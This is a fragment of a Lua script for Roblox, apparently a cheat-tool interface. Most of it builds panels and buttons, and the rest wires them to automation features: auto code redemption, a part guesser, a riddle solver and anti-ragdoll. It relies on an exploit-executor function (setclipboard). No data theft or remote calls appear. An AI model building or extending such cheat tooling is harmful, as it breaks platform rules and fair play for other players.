G.TextButton_34.Text = "TEST CODE"
G.TextButton_34.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_34.TextSize = 12
G.TextButton_34.Parent = G.Frame_456

-- UICorner_340 (UICorner)
G.UICorner_340 = Instance.new("UICorner")
G.UICorner_340.Parent = G.TextButton_34

-- UIStroke_47 (UIStroke)
G.UIStroke_47 = Instance.new("UIStroke")
G.UIStroke_47.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_47.Transparency = 0.20000000298023224
G.UIStroke_47.Parent = G.TextButton_34

-- UIScale_43 (UIScale)
G.UIScale_43 = Instance.new("UIScale")
G.UIScale_43.Parent = G.TextButton_34

-- Frame_457 (Frame)
G.Frame_457 = Instance.new("Frame")
G.Frame_457.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_457.BackgroundTransparency = 1
G.Frame_457.BorderSizePixel = 0
G.Frame_457.Size = UDim2.new(1, 0, 1, 0)
G.Frame_457.ZIndex = 4
G.Frame_457.Parent = G.TextButton_34

-- UICorner_341 (UICorner)
G.UICorner_341 = Instance.new("UICorner")
G.UICorner_341.Parent = G.Frame_457

-- TextButton_35 (TextButton)
G.TextButton_35 = Instance.new("TextButton")
G.TextButton_35.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.TextButton_35.BorderSizePixel = 0
G.TextButton_35.Position = UDim2.new(0.40000000596046448, 4, 0, 0)
G.TextButton_35.Size = UDim2.new(0.60000002384185791, -4, 1, 0)
G.TextButton_35.AutoButtonColor = false
G.TextButton_35.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextButton_35.Text = "SEND"
G.TextButton_35.TextColor3 = Color3.fromRGB(30, 12, 4)
G.TextButton_35.TextSize = 13
G.TextButton_35.Parent = G.Frame_456

-- UICorner_342 (UICorner)
G.UICorner_342 = Instance.new("UICorner")
G.UICorner_342.Parent = G.TextButton_35

-- UIGradient_16 (UIGradient)
G.UIGradient_16 = Instance.new("UIGradient")
G.UIGradient_16.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)), ColorSequenceKeypoint.new(1, Color3.fromRGB(179, 157, 156))})
G.UIGradient_16.Rotation = 90
G.UIGradient_16.Parent = G.TextButton_35

-- UIScale_44 (UIScale)
G.UIScale_44 = Instance.new("UIScale")
G.UIScale_44.Parent = G.TextButton_35

-- Frame_458 (Frame)
G.Frame_458 = Instance.new("Frame")
G.Frame_458.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_458.BackgroundTransparency = 1
G.Frame_458.BorderSizePixel = 0
G.Frame_458.Size = UDim2.new(1, 0, 1, 0)
G.Frame_458.ZIndex = 4
G.Frame_458.Parent = G.TextButton_35

-- UICorner_343 (UICorner)
G.UICorner_343 = Instance.new("UICorner")
G.UICorner_343.Parent = G.Frame_458

-- TextLabel_27 (TextLabel)
G.TextLabel_27 = Instance.new("TextLabel")
G.TextLabel_27.BackgroundTransparency = 1
G.TextLabel_27.LayoutOrder = 3
G.TextLabel_27.Size = UDim2.new(1, -4, 0, 14)
G.TextLabel_27.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Medium, Enum.FontStyle.Normal)
G.TextLabel_27.Text = ""
G.TextLabel_27.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_27.TextSize = 10
G.TextLabel_27.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_27.Parent = G.Frame_454

-- AntiRagdoll (Frame)
G.AntiRagdoll = Instance.new("Frame")
G.AntiRagdoll.Name = "AntiRagdoll"
G.AntiRagdoll.Active = true
G.AntiRagdoll.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.AntiRagdoll.BorderSizePixel = 0
G.AntiRagdoll.ClipsDescendants = true
G.AntiRagdoll.Size = UDim2.new(0, 260, 0, 190)
G.AntiRagdoll.Visible = false
G.AntiRagdoll.Parent = G.TracedHalloween

-- UICorner_344 (UICorner)
G.UICorner_344 = Instance.new("UICorner")
G.UICorner_344.CornerRadius = UDim.new(0, 14)
G.UICorner_344.Parent = G.AntiRagdoll

-- UIGradient_17 (UIGradient)
G.UIGradient_17 = Instance.new("UIGradient")
G.UIGradient_17.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, Color3.fromRGB(20, 12, 30)), ColorSequenceKeypoint.new(0.69999998807907104, Color3.fromRGB(8, 6, 11)), ColorSequenceKeypoint.new(1, Color3.fromRGB(13, 9, 18))})
G.UIGradient_17.Rotation = 90
G.UIGradient_17.Parent = G.AntiRagdoll

-- UIStroke_48 (UIStroke)
G.UIStroke_48 = Instance.new("UIStroke")
G.UIStroke_48.Color = Color3.fromRGB(214, 104, 36)
G.UIStroke_48.Thickness = 1.5
G.UIStroke_48.Transparency = 0.44999998807907104
G.UIStroke_48.Parent = G.AntiRagdoll

-- Pop_5 (UIScale)
G.Pop_5 = Instance.new("UIScale")
G.Pop_5.Name = "Pop"
G.Pop_5.Parent = G.AntiRagdoll

-- Frame_459 (Frame)
G.Frame_459 = Instance.new("Frame")
G.Frame_459.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_459.BorderSizePixel = 0
G.Frame_459.Size = UDim2.new(1, 0, 0, 44)
G.Frame_459.Parent = G.AntiRagdoll

-- UICorner_345 (UICorner)
G.UICorner_345 = Instance.new("UICorner")
G.UICorner_345.CornerRadius = UDim.new(0, 14)
G.UICorner_345.Parent = G.Frame_459

-- Frame_460 (Frame)
G.Frame_460 = Instance.new("Frame")
G.Frame_460.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_460.BorderSizePixel = 0
G.Frame_460.Position = UDim2.new(0, 0, 1, -14)
G.Frame_460.Size = UDim2.new(1, 0, 0, 14)
G.Frame_460.Parent = G.Frame_459

-- Frame_461 (Frame)
G.Frame_461 = Instance.new("Frame")
G.Frame_461.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_461.BorderSizePixel = 0
G.Frame_461.Position = UDim2.new(0, 0, 1, -1)
G.Frame_461.Size = UDim2.new(1, 0, 0, 1)
G.Frame_461.ZIndex = 2
G.Frame_461.Parent = G.Frame_459

-- UIGradient_18 (UIGradient)
G.UIGradient_18 = Instance.new("UIGradient")
G.UIGradient_18.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 0.30000001192092896, 0), NumberSequenceKeypoint.new(1, 1, 0)})
G.UIGradient_18.Parent = G.Frame_461

-- Frame_462 (Frame)
G.Frame_462 = Instance.new("Frame")
G.Frame_462.BackgroundColor3 = Color3.fromRGB(236, 150, 84)
G.Frame_462.BorderSizePixel = 0
G.Frame_462.Position = UDim2.new(0, -70, 1, -1)
G.Frame_462.Size = UDim2.new(0, 70, 0, 1)
G.Frame_462.ZIndex = 3
G.Frame_462.Parent = G.Frame_459

-- UIGradient_19 (UIGradient)
G.UIGradient_19 = Instance.new("UIGradient")
G.UIGradient_19.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 1, 0), NumberSequenceKeypoint.new(0.5, 0.15000000596046448, 0), NumberSequenceKeypoint.new(1, 1, 0)})
G.UIGradient_19.Parent = G.Frame_462

-- ImageLabel_5 (ImageLabel)
G.ImageLabel_5 = Instance.new("ImageLabel")
G.ImageLabel_5.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.ImageLabel_5.BorderSizePixel = 0
G.ImageLabel_5.Position = UDim2.new(0, 12, 0.5, -12)
G.ImageLabel_5.Size = UDim2.new(0, 24, 0, 24)
G.ImageLabel_5.Image = "rbxthumb://type=Asset&id=129730513254619&w=150&h=150"
G.ImageLabel_5.ScaleType = Enum.ScaleType.Crop
G.ImageLabel_5.Parent = G.Frame_459

-- UICorner_346 (UICorner)
G.UICorner_346 = Instance.new("UICorner")
G.UICorner_346.CornerRadius = UDim.new(0, 12)
G.UICorner_346.Parent = G.ImageLabel_5

-- UIStroke_49 (UIStroke)
G.UIStroke_49 = Instance.new("UIStroke")
G.UIStroke_49.Color = Color3.fromRGB(214, 104, 36)
G.UIStroke_49.Thickness = 1.5
G.UIStroke_49.Transparency = 0.20000000298023224
G.UIStroke_49.Parent = G.ImageLabel_5

-- TextLabel_28 (TextLabel)
G.TextLabel_28 = Instance.new("TextLabel")
G.TextLabel_28.BackgroundTransparency = 1
G.TextLabel_28.Position = UDim2.new(0, 44, 0, 0)
G.TextLabel_28.Size = UDim2.new(1, -132, 1, 0)
G.TextLabel_28.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextLabel_28.Text = "ANTI RAGDOLL"
G.TextLabel_28.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextLabel_28.TextSize = 15
G.TextLabel_28.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_28.Parent = G.Frame_459

-- TextButton_36 (TextButton)
G.TextButton_36 = Instance.new("TextButton")
G.TextButton_36.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_36.BorderSizePixel = 0
G.TextButton_36.Position = UDim2.new(1, -28, 0.5, -11)
G.TextButton_36.Size = UDim2.new(0, 22, 0, 22)
G.TextButton_36.AutoButtonColor = false
G.TextButton_36.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_36.Text = "X"
G.TextButton_36.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_36.TextSize = 12
G.TextButton_36.Parent = G.Frame_459

-- UICorner_347 (UICorner)
G.UICorner_347 = Instance.new("UICorner")
G.UICorner_347.Parent = G.TextButton_36

-- UIStroke_50 (UIStroke)
G.UIStroke_50 = Instance.new("UIStroke")
G.UIStroke_50.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_50.Transparency = 0.20000000298023224
G.UIStroke_50.Parent = G.TextButton_36

-- UIScale_45 (UIScale)
G.UIScale_45 = Instance.new("UIScale")
G.UIScale_45.Parent = G.TextButton_36

-- Frame_463 (Frame)
G.Frame_463 = Instance.new("Frame")
G.Frame_463.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_463.BackgroundTransparency = 1
G.Frame_463.BorderSizePixel = 0
G.Frame_463.Size = UDim2.new(1, 0, 1, 0)
G.Frame_463.ZIndex = 4
G.Frame_463.Parent = G.TextButton_36

-- UICorner_348 (UICorner)
G.UICorner_348 = Instance.new("UICorner")
G.UICorner_348.Parent = G.Frame_463

-- Frame_464 (Frame)
G.Frame_464 = Instance.new("Frame")
G.Frame_464.BackgroundTransparency = 1
G.Frame_464.Position = UDim2.new(0, 12, 0, 50)
G.Frame_464.Size = UDim2.new(1, -24, 1, -58)
G.Frame_464.Parent = G.AntiRagdoll

-- UIListLayout_6 (UIListLayout)
G.UIListLayout_6 = Instance.new("UIListLayout")
G.UIListLayout_6.Padding = UDim.new(0, 8)
G.UIListLayout_6.SortOrder = Enum.SortOrder.LayoutOrder
G.UIListLayout_6.Parent = G.Frame_464

-- Frame_465 (Frame)
G.Frame_465 = Instance.new("Frame")
G.Frame_465.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_465.BackgroundTransparency = 0.10000000149011612
G.Frame_465.BorderSizePixel = 0
G.Frame_465.LayoutOrder = 1
G.Frame_465.Size = UDim2.new(1, 0, 0, 38)
G.Frame_465.Parent = G.Frame_464

-- UICorner_349 (UICorner)
G.UICorner_349 = Instance.new("UICorner")
G.UICorner_349.CornerRadius = UDim.new(0, 9)
G.UICorner_349.Parent = G.Frame_465

-- UIStroke_51 (UIStroke)
G.UIStroke_51 = Instance.new("UIStroke")
G.UIStroke_51.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_51.Transparency = 0.30000001192092896
G.UIStroke_51.Parent = G.Frame_465

-- Frame_466 (Frame)
G.Frame_466 = Instance.new("Frame")
G.Frame_466.BackgroundColor3 = Color3.fromRGB(196, 64, 64)
G.Frame_466.BorderSizePixel = 0
G.Frame_466.Position = UDim2.new(0, 12, 0.5, -4)
G.Frame_466.Size = UDim2.new(0, 8, 0, 8)
G.Frame_466.Parent = G.Frame_465

-- UICorner_350 (UICorner)
G.UICorner_350 = Instance.new("UICorner")
G.UICorner_350.CornerRadius = UDim.new(0, 4)
G.UICorner_350.Parent = G.Frame_466

-- TextLabel_29 (TextLabel)
G.TextLabel_29 = Instance.new("TextLabel")
G.TextLabel_29.BackgroundTransparency = 1
G.TextLabel_29.Position = UDim2.new(0, 28, 0, 0)
G.TextLabel_29.Size = UDim2.new(1, -32, 1, 0)
G.TextLabel_29.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_29.Text = "disabled"
G.TextLabel_29.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_29.TextSize = 12
G.TextLabel_29.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_29.Parent = G.Frame_465

-- TextButton_37 (TextButton)
G.TextButton_37 = Instance.new("TextButton")
G.TextButton_37.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.TextButton_37.BorderSizePixel = 0
G.TextButton_37.LayoutOrder = 2
G.TextButton_37.Size = UDim2.new(1, 0, 0, 40)
G.TextButton_37.AutoButtonColor = false
G.TextButton_37.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextButton_37.Text = "ENABLE"
G.TextButton_37.TextColor3 = Color3.fromRGB(30, 12, 4)
G.TextButton_37.TextSize = 13
G.TextButton_37.Parent = G.Frame_464

-- UICorner_351 (UICorner)
G.UICorner_351 = Instance.new("UICorner")
G.UICorner_351.Parent = G.TextButton_37

-- UIGradient_20 (UIGradient)
G.UIGradient_20 = Instance.new("UIGradient")
G.UIGradient_20.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)), ColorSequenceKeypoint.new(1, Color3.fromRGB(179, 157, 156))})
G.UIGradient_20.Rotation = 90
G.UIGradient_20.Parent = G.TextButton_37

-- UIScale_46 (UIScale)
G.UIScale_46 = Instance.new("UIScale")
G.UIScale_46.Parent = G.TextButton_37

-- Frame_467 (Frame)
G.Frame_467 = Instance.new("Frame")
G.Frame_467.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_467.BackgroundTransparency = 1
G.Frame_467.BorderSizePixel = 0


-- UICorner_352 (UICorner)
G.UICorner_352 = Instance.new("UICorner")
G.UICorner_352.Parent = G.Frame_467

-- TextLabel_30 (TextLabel)
G.TextLabel_30 = Instance.new("TextLabel")
G.TextLabel_30.BackgroundTransparency = 1
G.TextLabel_30.LayoutOrder = 3
G.TextLabel_30.Size = UDim2.new(1, 0, 0, 30)
G.TextLabel_30.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Medium, Enum.FontStyle.Normal)
G.TextLabel_30.Text = "rigidifies your character and strips ragdoll forces / states"
G.TextLabel_30.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_30.TextSize = 10
G.TextLabel_30.TextWrapped = true
G.TextLabel_30.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_30.Parent = G.Frame_464

-- mount
G.TracedHalloween.Parent = game:GetService("Players").LocalPlayer:WaitForChild("PlayerGui")
return G
end)()
state.externalShell = tracedUI.TracedHalloween
state.externalShell.Enabled = true
gui.Enabled = true
panel.Visible = false
shadow.Visible = false

local function setSwitch(buttonObject, enabled)
    if not buttonObject then return end
    buttonObject:SetAttribute("on", enabled == true)
    buttonObject.Text = enabled and "ON" or "OFF"
    buttonObject.BackgroundTransparency = 0.08
    buttonObject.TextColor3 = Color3.fromRGB(234, 226, 214)
    buttonObject.TextSize = 10
    buttonObject.BackgroundColor3 = enabled and Color3.fromRGB(214, 104, 36) or Color3.fromRGB(31, 23, 37)
end
local function showAetherion()
    state.externalShell.Enabled = false
    gui.Enabled = true
    panel.Visible = true
    shadow.Visible = true
    fit(false)
    refresh()
end
local function showTraced()
    panel.Visible = false
    shadow.Visible = false
    state.externalShell.Enabled = true
end

-- Top navigation: each item opens the matching preserved Aetherion tool.
tracedUI.TextButton.Activated:Connect(function()
    showAetherion()
    openAdminWindow()
end)
tracedUI.TextButton_2.Activated:Connect(function()
    showAetherion()
    openRiddleWindow()
end)
tracedUI.TextButton_3.Activated:Connect(function()
    showAetherion()
    senderButton:Activate()
end)
tracedUI.TextButton_4.Text = "Settings"
tracedUI.TextButton_4.Activated:Connect(showAetherion)
tracedUI.TextButton_5.Text = "×"
tracedUI.TextButton_5.Activated:Connect(showAetherion)

-- Code entry controls use the original game's confirmed code-submission adapter.
tracedUI.TextButton_6.Activated:Connect(function()
    local value = tostring(tracedUI.TextBox.Text or "")
    if value ~= "" and type(setclipboard) == "function" then
        pcall(setclipboard, value)
    end
end)
tracedUI.TextButton_7.Activated:Connect(function()
    tracedUI.TextBox.Text = ""
    engine:clear()
    if riddleSolver then riddleSolver:clear() end
end)
tracedUI.TextButton_8.Activated:Connect(function()
    local value = tostring(tracedUI.TextBox.Text or ""):gsub("^%s+", ""):gsub("%s+$", "")
    if value == "" then
        tracedUI.TextLabel_2.Text = "enter a code first"
        return
    end
    local ready, reason = adapterReady()
    if not ready then
        tracedUI.TextLabel_2.Text = tostring(reason or "game not ready")
        return
    end
    submitCode(value, function(success, message)
        tracedUI.TextLabel_2.Text = tostring(message or (success and "redeemed" or "not redeemed"))
    end)
end)

-- Map the second UI's settings rows to the five automation switches that exist
-- in the original source. No unrelated Traced-only feature is fabricated.
tracedUI.TextLabel_16.Text = "AUTO REDEEM"
tracedUI.TextLabel_17.Text = "AUTO PART GUESSER"
tracedUI.TextLabel_18.Text = "AI RIDDLE SOLVER"
tracedUI.TextLabel_19.Text = "AUTO MODE"
tracedUI.TextLabel_20.Text = "PARTS MODE"
local function toggleEngine(field)
    if field == "enabled" then
        engine:setEnabled(not engine.enabled)
        if engine.enabled then ensureSetup() end
        setSwitch(tracedUI.TextButton_26, engine.enabled)
    elseif field == "guess" then
        engine:setGuess(not engine.guess)
        setSwitch(tracedUI.TextButton_27, engine.guess)
    elseif field == "riddle" then
        local value = not riddleSolver.enabled
        if engine.autoMode then engine:setAutoMode(false) end
        riddleSolver:setEnabled(value, true)
        state.riddleBeforeAuto = value
        if value then ensureSetup() end
        setSwitch(tracedUI.TextButton_28, value)
    elseif field == "auto" then
        local value = not engine.autoMode
        if value then state.riddleBeforeAuto = riddleSolver.enabled end
        engine:setAutoMode(value)
        if state.syncAutoSolver then state.syncAutoSolver() end
        if value then ensureSetup() end
        setSwitch(tracedUI.TextButton_29, value)
    elseif field == "parts" then
        engine:setPartsMode(not engine.partsMode)
        setSwitch(tracedUI.TextButton_30, engine.partsMode)
    end
    refresh()
end
tracedUI.TextButton_26.Activated:Connect(function() toggleEngine("enabled") end)
tracedUI.TextButton_27.Activated:Connect(function() toggleEngine("guess") end)
tracedUI.TextButton_28.Activated:Connect(function() toggleEngine("riddle") end)
tracedUI.TextButton_29.Activated:Connect(function() toggleEngine("auto") end)
tracedUI.TextButton_30.Activated:Connect(function() toggleEngine("parts") end)
tracedUI.TextButton_21.Activated:Connect(function()
    if not engine.enabled then engine:setEnabled(true) end
    ensureSetup()
    setSwitch(tracedUI.TextButton_26, engine.enabled)
    tracedUI.TextLabel_2.Text = "auto redeem started"
end)
tracedUI.TextButton_31.Activated:Connect(function()
    engine:clear()
    if riddleSolver then riddleSolver:clear() end
    tracedUI.TextLabel_2.Text = "cleared pending codes"
end)
tracedUI.TextButton_37.Text = "ANTI-RAGDOLL"
tracedUI.TextButton_37.Activated:Connect(function()
    if adminHelper then
        local value = not adminHelper.antiRagdoll
        if value then loadHelperRuntime() end
        adminHelper:setAntiRagdoll(value)
        tracedUI.TextButton_37.Text = value and "DISABLE" or "ENABLE"
    end
end)

-- Initial switch state mirrors the preserved feature controllers.
setSwitch(tracedUI.TextButton_26, engine.enabled)
setSwitch(tracedUI.TextButton_27, engine.guess)
setSwitch(tracedUI.TextButton_28, riddleSolver.enabled)
setSwitch(tracedUI.TextButton_29, engine.autoMode)
setSwitch(tracedUI.TextButton_30, engine.partsMode)
tracedUI.TextLabel_2.Text = "Aetherion features connected"
tracedUI.TracedHalloween:SetAttribute("aetherion_backend", true)
